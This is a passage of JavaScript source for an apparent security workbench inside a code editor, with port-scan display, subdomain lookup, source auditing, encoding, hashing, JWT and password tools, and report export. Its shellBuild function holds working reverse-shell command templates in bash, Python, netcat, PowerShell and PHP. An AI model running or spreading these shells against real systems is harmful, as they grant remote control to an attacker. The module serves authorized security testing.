  const node=this.$('#csPortsResult');node.innerHTML=`<div class="cs-result-summary">${esc(data.host)} (${esc(data.address)}) · <strong>${data.open_count}</strong> open of ${data.checked_count} checked</div><div class="cs-port-grid">${data.ports.map(port=>`<span class="${port.state==='open'?'open':''}">${port.port}${port.service?' · '+esc(port.service):''}<small>${esc(port.state)}${port.banner?' · '+esc(port.banner):''}</small></span>`).join('')}</div><p class="cs-note">${esc(data.scope)}</p>`;
  this.addHistory('Port scan',target,`${data.open_count} open of ${data.checked_count}`,{host:data.host,open_count:data.open_count,checked_count:data.checked_count,open:data.ports.filter(port=>port.state==='open')});this.status(`Port scan complete · ${data.open_count} open ports.`,'complete');
 },
 async netSubdomains(){
  const target=this.requireTarget();this.status('Searching certificate-transparency logs…','scanning');const data=await this.api('/cybersecurity/subdomains',{target,authorized:true});this.state.subdomains=data;
  const node=this.$('#csSubdomainsResult');node.innerHTML=data.error&&!data.subdomains.length?`<div class="cs-error">${esc(data.error)}</div>`:`<div class="cs-result-summary">${esc(data.domain)} · ${data.count} names · ${esc(data.source)}</div>${data.subdomains.length?`<div class="cs-subdomains">${data.subdomains.map(name=>`<code>${esc(name)}</code>`).join('')}</div><div class="cs-actions"><button type="button" class="quiet" data-action="copySubdomains">Copy all</button></div>`:'<div class="cs-empty">No names found in certificate-transparency logs.</div>'}`;
  this.addHistory('CT subdomains',target,`${data.count} names`,{domain:data.domain,count:data.count,subdomains:data.subdomains.slice(0,100)});this.status('Certificate-transparency search complete.','complete');
 },
 copySubdomains(){if(this.state.subdomains?.subdomains)copyText(this.state.subdomains.subdomains.join('\n')).then(ok=>this.status(ok?'Subdomains copied.':'Could not access the clipboard.','complete'))},
 sourceChoose(){this.onClose?.();const workspace=$('#workspace');if(workspace)workspace.click();else this.status('Use the Project folder control in the McCode sidebar to choose a folder.')},
 async sourceScan(){
  const source=this.state.source;const button=this.$('#csSourceScanBtn');const progress=this.$('#csSourceProgress');
  if(source.scanning){source.generation++;source.scanning=false;source.hasRun=source.fileCount>0;if(button)button.textContent='Scan project';if(progress)progress.hidden=true;this.status('Scan cancelled. Completed file checks are shown below.');this.renderSource();return}
  const generation=++source.generation;source.scanning=true;source.hasRun=false;source.findings=[];source.fileCount=0;source.skipped=0;this.renderSource();
  if(button)button.textContent='Cancel scan';if(progress){progress.hidden=false;progress.querySelector('i').style.width='0'}
  this.$('#csSourceExport').disabled=true;
  try{
   const cfg=await this.get('/config');const workspace=String(cfg.workspace||'').trim();const rootNode=this.$('#csSourceRoot');rootNode.textContent=workspace||'No project folder selected';rootNode.title=workspace;
   if(!workspace)throw new Error('Choose a project folder before scanning.');
   if(looksLikeBuildOutput(workspace)){this.status('This folder looks like build output. Choose the editable source project in the McCode sidebar, then scan that folder.','error');return}
   const normalizedRoot=workspace.replace(/[\\/]+$/,'').replace(/\\/g,'/').toLowerCase();const queue=[{path:workspace,depth:0}],visited=new Set(),files=[];
   while(queue.length&&files.length<500&&generation===source.generation){const current=queue.shift();const key=current.path.replace(/\\/g,'/').toLowerCase();if(visited.has(key))continue;visited.add(key);if(key!==normalizedRoot&&!key.startsWith(normalizedRoot+'/'))continue;let listing;try{listing=await this.get('/files?path='+encodeURIComponent(current.path))}catch{source.skipped++;continue}for(const entry of listing.entries||[]){const leaf=String(entry.name||'');if(entry.directory){if(current.depth<8&&!skippedDirs.has(leaf.toLowerCase()))queue.push({path:entry.path,depth:current.depth+1});continue}const extension=(leaf.match(/\.[^.]+$/)||[''])[0].toLowerCase();if(sourceExt.has(extension)||leaf.toLowerCase()==='.env')files.push(entry.path);if(files.length>=500)break}if(progress)progress.querySelector('i').style.width=files.length?`${Math.min(60,Math.round(files.length/500*60))}%`:'3%';this.status(`Indexing project · ${files.length} source files found · ${queue.length} folders left`,'scanning')}
   const unique=[...new Set(files)].slice(0,500);
   for(let index=0;index<unique.length&&generation===source.generation;index++){const path=unique[index];try{const result=await this.get('/file?path='+encodeURIComponent(path));if(generation!==source.generation)return;source.findings.push(...inspectText(path,result.content||''));source.fileCount++}catch{source.skipped++}if(progress)progress.querySelector('i').style.width=`${60+Math.round((index+1)/unique.length*40)}%`;if(index%5===0||index===unique.length-1)this.status(`Reviewing source · ${source.fileCount} files checked · ${source.findings.length} findings`,'scanning')}
   if(generation!==source.generation)return;
   source.findings.sort((a,b)=>LEVELS.indexOf(a.level)-LEVELS.indexOf(b.level)||a.path.localeCompare(b.path)||a.line-b.line);source.hasRun=true;
   this.addHistory('Source audit',workspace,`${source.findings.length} findings · ${source.fileCount} files`,{files:source.fileCount,findings:source.findings.length});
   this.status(`Review complete · ${source.fileCount} source files checked · ${source.findings.length} findings${source.skipped?` · ${source.skipped} skipped`:''}. Static findings need human review.`,source.findings.length?'complete':'clean');
  }catch(error){if(generation===source.generation)this.status(`Scan could not complete · ${error.message}`,'error')}finally{if(generation===source.generation){source.scanning=false;if(button)button.textContent='Scan again';if(progress)progress.hidden=true;const exportButton=this.$('#csSourceExport');if(exportButton)exportButton.disabled=!source.hasRun;this.renderSource()}}
 },
 sourceExport(){const source=this.state.source;const report={generated_at:new Date().toISOString(),workspace:this.$('#csSourceRoot')?.textContent||'',scan_type:'read-only static heuristics',rules:RULES.map(({id,level,title})=>({id,level,title})),files_reviewed:source.fileCount,findings:source.findings.map(({id,level,title,path,line,why,fix})=>({id,level,title,path,line,why,fix}))};download('mccode-cybersecurity-source-audit.json',JSON.stringify(report,null,2));this.status('Source audit report downloaded.','complete')},
 quickBaseline(){this.switchTab('web');this.webBaseline()},quickPorts(){this.switchTab('network');this.netPorts()},quickDns(){this.switchTab('network');this.netDns()},quickTls(){this.switchTab('network');this.netTls()},quickFingerprint(){this.switchTab('web');this.webFingerprint()},quickSource(){this.switchTab('source')},
 refreshTools(){return this.loadTools()},
 codec(button){
  const input=String(this.$('#csCodecInput')?.value||'');if(input.length>100000)throw new Error('Input is limited to 100,000 characters.');const op=button.dataset.op;let output='';
  const bytes=new TextEncoder().encode(input);
  if(op==='base64e')output=btoa(String.fromCharCode(...bytes));
  else if(op==='base64d'){const clean=input.replace(/\s+/g,'');if(!/^[A-Za-z0-9+/]*={0,2}$/.test(clean)||clean.length%4===1)throw new Error('Input is not valid Base64.');output=new TextDecoder().decode(Uint8Array.from(atob(clean),char=>char.charCodeAt(0)))}
  else if(op==='urle')output=encodeURIComponent(input);
  else if(op==='urld'){try{output=decodeURIComponent(input)}catch{throw new Error('Input is not valid URL-encoded text.')}}
  else if(op==='hexe')output=[...bytes].map(byte=>byte.toString(16).padStart(2,'0')).join('');
  else if(op==='hexd'){const clean=input.replace(/\s+/g,'');if(!/^[0-9a-fA-F]*$/.test(clean)||clean.length%2)throw new Error('Input is not valid hexadecimal.');output=new TextDecoder().decode(Uint8Array.from(clean.match(/../g)||[],byte=>parseInt(byte,16)))}
  else if(op==='htmle')output=input.replace(/[&<>"']/g,char=>({'&':'&amp;','<':'&lt;','>':'&gt;','"':'&quot;',"'":'&#39;'}[char]));
  else if(op==='rot13')output=input.replace(/[a-zA-Z]/g,char=>String.fromCharCode((char<='Z'?90:122)>=(char=char.charCodeAt(0)+13)?char:char-26));
  this.$('#csCodecOutput').textContent=output;this.status('Transformation complete.','complete');
 },
 copyCodec(){const text=this.$('#csCodecOutput')?.textContent||'';if(text)copyText(text).then(ok=>this.status(ok?'Output copied.':'Could not access the clipboard.','complete'))},
 async cryptoHash(){const text=String(this.$('#csHashInput')?.value||'');const algorithm=String(this.$('#csHashAlgo')?.value||'sha256');const data=await this.api('/cybersecurity/hash',{text,algorithm});this.$('#csHashOutput').textContent=JSON.stringify(data,null,2);this.status(`${algorithm} hash computed locally.`,'complete')},
 async cryptoHmac(){
  const text=String(this.$('#csHashInput')?.value||'');const key=String(this.$('#csHmacKey')?.value||'');if(!key)throw new Error('Enter an HMAC key.');
  const encoder=new TextEncoder();const cryptoKey=await crypto.subtle.importKey('raw',encoder.encode(key),{name:'HMAC',hash:'SHA-256'},false,['sign']);const signature=await crypto.subtle.sign('HMAC',cryptoKey,encoder.encode(text));const bytes=new Uint8Array(signature);const hex=[...bytes].map(byte=>byte.toString(16).padStart(2,'0')).join('');
  this.$('#csHashOutput').textContent=JSON.stringify({algorithm:'HMAC-SHA-256',hex,base64:btoa(String.fromCharCode(...bytes))},null,2);this.status('HMAC computed in the browser.','complete');
 },
 jwtDecode(){
  const token=String(this.$('#csJwtInput')?.value||'').trim();const parts=token.split('.');if(parts.length<2)throw new Error('Enter a JWT with header.payload.signature segments.');
  let header,payload;try{header=JSON.parse(base64urlDecode(parts[0]));payload=JSON.parse(base64urlDecode(parts[1]))}catch{throw new Error('The JWT header or payload is not valid Base64url-encoded JSON.')}
  const times={};for(const key of ['iat','nbf','exp']){if(typeof payload[key]==='number')times[key]=new Date(payload[key]*1000).toISOString()}const expired=typeof payload.exp==='number'&&payload.exp*1000<Date.now();
  this.$('#csJwtOutput').textContent=JSON.stringify({header,payload,times,expired,signature_present:parts.length===3&&!!parts[2]},null,2);this.status(expired?'JWT decoded; the exp claim is in the past.':'JWT decoded locally.','complete');
 },
 async jwtVerify(){
  const token=String(this.$('#csJwtInput')?.value||'').trim();const secret=String(this.$('#csJwtSecret')?.value||'');if(!secret)throw new Error('Enter the HMAC secret.');const parts=token.split('.');if(parts.length!==3)throw new Error('A signed JWT needs three segments.');
  let header;try{header=JSON.parse(base64urlDecode(parts[0]))}catch{throw new Error('The JWT header is invalid.')}
  const hashes={HS256:'SHA-256',HS384:'SHA-384',HS512:'SHA-512'};const algorithm=hashes[header.alg];if(!algorithm)throw new Error('Only HS256, HS384, and HS512 verification is supported. Token alg: '+String(header.alg));
  const encoder=new TextEncoder();const key=await crypto.subtle.importKey('raw',encoder.encode(secret),{name:'HMAC',hash:algorithm},false,['verify']);const signature=Uint8Array.from(atob(parts[2].replace(/-/g,'+').replace(/_/g,'/')+'='.repeat((4-parts[2].length%4)%4)),char=>char.charCodeAt(0));const valid=await crypto.subtle.verify('HMAC',key,signature,encoder.encode(parts[0]+'.'+parts[1]));
  this.$('#csJwtOutput').textContent=JSON.stringify({algorithm:header.alg,signature_valid:valid,note:valid?'Signature matches the supplied secret.':'Signature does not match the supplied secret.'},null,2);this.status(valid?'JWT signature verified.':'JWT signature did not match.','complete');
 },
 updatePassword(){
  const value=String(this.$('#csPasswordInput')?.value||'');const meter=this.$('#csPasswordMeter'),result=this.$('#csPasswordResult');if(!meter||!result)return;
  if(!value){meter.querySelector('i').style.width='0';result.textContent='Enter a password to estimate entropy.';return}
  let pool=0;if(/[a-z]/.test(value))pool+=26;if(/[A-Z]/.test(value))pool+=26;if(/[0-9]/.test(value))pool+=10;if(/[^a-zA-Z0-9]/.test(value))pool+=33;if(pool===0)pool=10;
  let entropy=value.length*Math.log2(pool);const lower=value.toLowerCase();const common=['password','123456','123456789','qwerty','letmein','admin','welcome','iloveyou','dragon','monkey','abc123','password1','qwerty123'];
  if(common.includes(lower))entropy=Math.min(entropy,12);if(/^(.)\1+$/.test(value))entropy=Math.min(entropy,10);if(/(?:0123|1234|2345|3456|abcd|qwer|asdf)/i.test(value))entropy*=0.8;
  const score=Math.max(0,Math.min(4,Math.floor(entropy/12)));const labels=['Very weak','Weak','Fair','Strong','Very strong'];const colors=['#ff8f8f','#ffc184','#f0dc84','#98dfb3','#7bd39d'];
  meter.querySelector('i').style.width=`${(score+1)*20}%`;meter.querySelector('i').style.background=colors[score];
  const suggestions=[];if(value.length<12)suggestions.push('use at least 12 characters');if(!/[A-Z]/.test(value)||!/[a-z]/.test(value))suggestions.push('mix letter case');if(!/[0-9]/.test(value))suggestions.push('add digits');if(!/[^a-zA-Z0-9]/.test(value))suggestions.push('add symbols');if(common.includes(lower))suggestions.push('avoid common passwords');
  result.innerHTML=`<strong style="color:${colors[score]}">${labels[score]}</strong><span>Estimated entropy: ${Math.round(entropy)} bits · Offline crack estimate at 10¹⁰ guesses/sec: ${esc(formatTime(Math.pow(2,entropy)/1e10))}</span>${suggestions.length?`<small>Suggestions: ${esc(suggestions.join(', '))}.</small>`:'<small>No basic composition suggestions.</small>'}`;
 },
 tokenGenerate(){
  const alphabet=String(this.$('#csTokenAlphabet')?.value||'hex');let length=Math.max(8,Math.min(256,Number(this.$('#csTokenLength')?.value)||32));let token='';
  if(alphabet==='uuid'){token=crypto.randomUUID?crypto.randomUUID():'';if(!token)throw new Error('UUID generation is unavailable in this browser.')}
  else if(alphabet==='base64url'){const bytes=crypto.getRandomValues(new Uint8Array(length));token=base64urlEncode(bytes).slice(0,length)}
  else{const chars=alphabet==='hex'?'0123456789abcdef':alphabet==='numeric'?'0123456789':'ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789';const values=crypto.getRandomValues(new Uint32Array(length));token=[...values].map(value=>chars[value%chars.length]).join('')}
  this.$('#csTokenOutput').textContent=token;this.status('Random token generated with the browser CSPRNG.','complete');
 },
 copyToken(){const text=this.$('#csTokenOutput')?.textContent||'';if(text)copyText(text).then(ok=>this.status(ok?'Token copied.':'Could not access the clipboard.','complete'))},
 hashIdentify(){
  const value=String(this.$('#csHashIdInput')?.value||'').trim();if(!value)throw new Error('Paste a hash first.');const candidates=[];const add=(name,note)=>candidates.push({name,note});
  if(/^\$2[aby]\$\d{2}\$[./A-Za-z0-9]{53}$/.test(value))add('bcrypt','Adaptive password hash; cost is encoded in the prefix.');
  if(/^\$argon2(id|i|d)\$/.test(value))add('Argon2','Memory-hard password hash.');
  if(/^\$6\$/.test(value))add('SHA-512 crypt','Linux shadow-style password hash.');
  if(/^\$5\$/.test(value))add('SHA-256 crypt','Linux shadow-style password hash.');
  if(/^\$1\$/.test(value))add('MD5 crypt','Legacy Unix password hash.');
  if(/^\$apr1\$/.test(value))add('Apache APR1 MD5','Legacy Apache htpasswd hash.');
  if(/^\*[A-F0-9]{40}$/i.test(value))add('MySQL 4.1+ / MariaDB','Double-SHA-1 password hash.');
  if(/^[a-f0-9]+$/i.test(value)){const bits=value.length*4;if(value.length===16)add('MySQL 3.x / 64-bit hash','Short legacy hash.');if(value.length===32){add('MD5','128-bit hash.');add('NTLM','Windows NT hash; same textual shape as MD5.')}if(value.length===40)add('SHA-1','160-bit hash.');if(value.length===56)add('SHA-224','224-bit hash.');if(value.length===64){add('SHA-256','256-bit hash.');add('SHA3-256 / BLAKE2s','Same length; identify from the producing system.')}if(value.length===96)add('SHA-384','384-bit hash.');if(value.length===128){add('SHA-512','512-bit hash.');add('SHA3-512 / BLAKE2b','Same length; identify from the producing system.')}if(![16,32,40,56,64,96,128].includes(value.length))add(`${bits}-bit hexadecimal value`,'Length does not match a common digest size.')}
  if(!candidates.length)add('Unknown format','No common hash signature matched. Check the source application and hash length.');
  this.$('#csHashIdResult').innerHTML=candidates.map(item=>`<div class="cs-hash-id"><strong>${esc(item.name)}</strong><span>${esc(item.note)}</span></div>`).join('');this.status(`${candidates.length} possible format${candidates.length===1?'':'s'} identified.`,'complete');
 },
 shellBuild(){
  const host=String(this.$('#csShellHost')?.value||'').trim();const port=Number(this.$('#csShellPort')?.value);const type=String(this.$('#csShellType')?.value||'bash');
  if(!/^[A-Za-z0-9._-]{1,253}$/.test(host))throw new Error('Enter a valid listener hostname or IP address.');if(!Number.isInteger(port)||port<1||port>65535)throw new Error('Enter a listener port from 1 to 65535.');
  const commands={
   bash:`bash -i >& /dev/tcp/${host}/${port} 0>&1`,
   python:`python3 -c 'import os,pty,socket;s=socket.socket();s.connect(("${host}",${port}));[os.dup2(s.fileno(),fd) for fd in (0,1,2)];pty.spawn("/bin/sh")'`,
   nc:`rm -f /tmp/mccode_fifo; mkfifo /tmp/mccode_fifo; cat /tmp/mccode_fifo | /bin/sh -i 2>&1 | nc ${host} ${port} > /tmp/mccode_fifo`,
   powershell:`$client = New-Object System.Net.Sockets.TCPClient('${host}',${port});$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0,$i);$sendback = (iex $data 2>&1 | Out-String);$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()`,
   php:`php -r '$sock=fsockopen("${host}",${port});exec("/bin/sh -i <&3 >&3 2>&3");'`
  };
  this.$('#csShellOutput').textContent=commands[type];this.status('Reverse-shell command generated. Review before use.','complete');
 },
 copyShell(){const text=this.$('#csShellOutput')?.textContent||'';if(text)copyText(text).then(ok=>this.status(ok?'Command copied.':'Could not access the clipboard.','complete'))},
 toolBuild(){
  const tool=TOOL_TEMPLATES.find(item=>item.id===this.$('#csToolSelect')?.value);if(!tool)throw new Error('Select a tool.');const raw=String(this.$('#csToolTarget')?.value||'').trim()||String(this.$('#csTarget')?.value||'').trim();if(!raw)throw new Error('Enter a target in the workbench target field or the override field.');
  const host=hostFromTarget(raw);const origin=originFromTarget(raw);const domain=host.replace(/^www\./,'');if(!host)throw new Error('Could not derive a hostname from the target.');
  this.$('#csToolCommand').value=tool.build(host,origin,domain);this.status(`${tool.name} command built. Review and edit before running.`,'complete');
 },
 toolCopy(){const text=this.$('#csToolCommand')?.value||'';if(!text)throw new Error('Build a command first.');copyText(text).then(ok=>this.status(ok?'Command copied.':'Could not access the clipboard.','complete'))},
 async toolRun(){
  const command=String(this.$('#csToolCommand')?.value||'').trim();if(!command)throw new Error('Build or enter a command first.');
  if(!window.confirm('Run this command locally with your user permissions?\n\n'+command))return;
  const output=this.$('#csToolOutput');output.hidden=false;output.textContent='Running…';this.status('Running the reviewed command in the local terminal…','scanning');
  const cfg=await this.get('/config');const response=await fetch('/api/terminal',{method:'POST',headers:{'Content-Type':'application/json','X-McCode':'1'},body:JSON.stringify({command,cwd:cfg.workspace||undefined,timeout:120})});const data=await response.json().catch(()=>({}));if(!response.ok)throw new Error(data.detail||data.error||`Command failed (${response.status})`);
  output.textContent=`Exit code: ${data.exit_code??'unknown'}\nWorking directory: ${data.cwd||''}\n\n${data.output||'(no output)'}`;this.status(`Command finished with exit code ${data.exit_code??'unknown'}.`,data.exit_code===0?'complete':'error');
 },
 reportJson(){const report=this.collectReport();download('mccode-cybersecurity-report.json',JSON.stringify(report,null,2));this.status('JSON report downloaded.','complete')},
 reportMarkdown(){const report=this.collectReport();download('mccode-cybersecurity-report.md',this.markdownReport(report),'text/markdown')},
 reportHtml(){const report=this.collectReport();download('mccode-cybersecurity-report.html',this.htmlReport(report),'text/html')},
 markdownReport(report){
  const lines=['# McCode CyberSecurity report','',`Generated: ${report.generated_at}`,`Target: ${report.target||'(not set)'}`,'','## Web baseline'];
  if(report.baseline){lines.push(`HTTP ${report.baseline.http_status??'unavailable'} · ${report.baseline.summary.findings} findings · ${report.baseline.summary.passed} passed`,'');for(const check of report.baseline.checks)lines.push(`- **${check.status.toUpperCase()}${check.status==='finding'?' / '+check.severity:''}** ${check.label}: ${check.evidence}`)}
  else lines.push('No baseline run.');
  lines.push('','## Network','');
  if(report.dns)lines.push(`- DNS: ${report.dns.records.map(record=>record.address).join(', ')||'no records'}`);
  if(report.tls)lines.push(`- TLS: ${report.tls.certificate.tls_version} · expires ${report.tls.certificate.expires_at} · ${report.tls.certificate.subject}`);
  if(report.ports)lines.push(`- Ports: ${report.ports.open_count} open of ${report.ports.checked_count} (${report.ports.ports.filter(port=>port.state==='open').map(port=>port.port).join(', ')||'none'})`);
  if(report.subdomains)lines.push(`- CT subdomains: ${report.subdomains.count}`);
  if(!report.dns&&!report.tls&&!report.ports&&!report.subdomains)lines.push('No network checks run.');
  lines.push('','## Source audit','',`${report.source.files_reviewed} files reviewed · ${report.source.findings.length} findings`,'');
  for(const finding of report.source.findings)lines.push(`- **${finding.level.toUpperCase()}** ${finding.title} — ${finding.path}:${finding.line} (${finding.id})`,`  - ${finding.why}`,`  - Fix: ${finding.fix}`);
  lines.push('','## Scope and limitations','','Authorized, low-impact checks only. Findings are heuristic leads, not proof of exploitability. Source lines and secret values are omitted from this report.','');
  return lines.join('\n');
 },
 htmlReport(report){
  const section=(title,body)=>`<section><h2>${esc(title)}</h2>${body}</section>`;const list=(items)=>items.length?`<ul>${items.map(item=>`<li>${item}</li>`).join('')}</ul>`:'<p>None.</p>';
  const baseline=report.baseline?`<p>HTTP ${esc(report.baseline.http_status??'unavailable')} · ${report.baseline.summary.findings} findings · ${report.baseline.summary.passed} passed</p>${list(report.baseline.checks.map(check=>`<strong>${esc(check.status)}${check.status==='finding'?' / '+esc(check.severity):''}</strong> ${esc(check.label)}: ${esc(check.evidence)}`))}`:'<p>No baseline run.</p>';
  const network=list([report.dns?`DNS: ${esc(report.dns.records.map(record=>record.address).join(', '))}`:null,report.tls?`TLS: ${esc(report.tls.certificate.tls_version)} · expires ${esc(report.tls.certificate.expires_at)}`:null,report.ports?`Ports: ${report.ports.open_count} open of ${report.ports.checked_count}`:null,report.subdomains?`CT subdomains: ${report.subdomains.count}`:null].filter(Boolean));
  const source=list(report.source.findings.map(finding=>`<strong>${esc(finding.level)}</strong> ${esc(finding.title)} — ${esc(finding.path)}:${finding.line} (${esc(finding.id)})<br><small>${esc(finding.fix)}</small>`));
  return `<!doctype html><html><head><meta charset="utf-8"><title>McCode CyberSecurity report</title><style>body{font:14px/1.55 system-ui,sans-serif;max-width:980px;margin:40px auto;padding:0 20px;color:#201a24;background:#faf8fb}h1{margin-bottom:4px}h2{margin-top:28px;border-bottom:1px solid #ddd;padding-bottom:6px}li{margin:7px 0}small{color:#5d5361}.meta{color:#6b5f70}</style></head><body><h1>CyberSecurity report</h1><p class="meta">Generated ${esc(report.generated_at)} · Target ${esc(report.target||'(not set)')}</p>${section('Web baseline',baseline)}${section('Network',network)}${section('Source audit',`<p>${report.source.files_reviewed} files reviewed · ${report.source.findings.length} findings</p>${source}`)}${section('Scope and limitations','<p>Authorized, low-impact checks only. Findings are heuristic leads, not proof of exploitability. Source lines and secret values are omitted.</p>')}</body></html>`;
 },
 reportClear(){this.state.baseline=null;this.state.cors=null;this.state.methods=null;this.state.securitytxt=null;this.state.robots=null;this.state.fingerprint=null;this.state.probe=null;this.state.dns=null;this.state.tls=null;this.state.ports=null;this.state.subdomains=null;this.state.source={findings:[],fileCount:0,skipped:0,hasRun:false,level:'all',scanning:false,generation:this.state.source.generation+1};for(const id of ['csBaselineResult','csCorsResult','csMethodsResult','csSecurityTxtResult','csRobotsResult','csFingerprintResult','csProbeResult','csDnsResult','csTlsResult','csPortsResult','csSubdomainsResult']){const node=this.$('#'+id);if(node)node.innerHTML=''}this.renderSource();this.renderReport();this.status('Session results cleared.')},
 // workbench actions complete

});
function openCyberSecurityDialog(){
 let dialog=document.getElementById('csCyberSecurityDialog');
 if(!dialog){
  dialog=document.createElement('dialog');dialog.id='csCyberSecurityDialog';dialog.className='security-review-dialog cybersecurity-dialog';dialog.setAttribute('aria-label','CyberSecurity workbench');
  const mountPoint=document.createElement('div');dialog.append(mountPoint);document.body.append(dialog);
  new Workbench(mountPoint,{embedded:false,onClose:()=>dialog.close()}).mount();
 }
 if(!dialog.open)dialog.showModal();
 return dialog;
}
function mountCyberSecurity(container,options){return new Workbench(container,options).mount()}
window.CyberSecurityWorkbench={mount:mountCyberSecurity,open:openCyberSecurityDialog};
window.mcSecurityReview={rules:RULES.map(({id,level,title})=>({id,level,title})),scanText:(path,text)=>inspectText(path,text),open:openCyberSecurityDialog};
const securityButton=document.getElementById('securityReviewBtn');
if(securityButton)securityButton.addEventListener('click',openCyberSecurityDialog);
})();
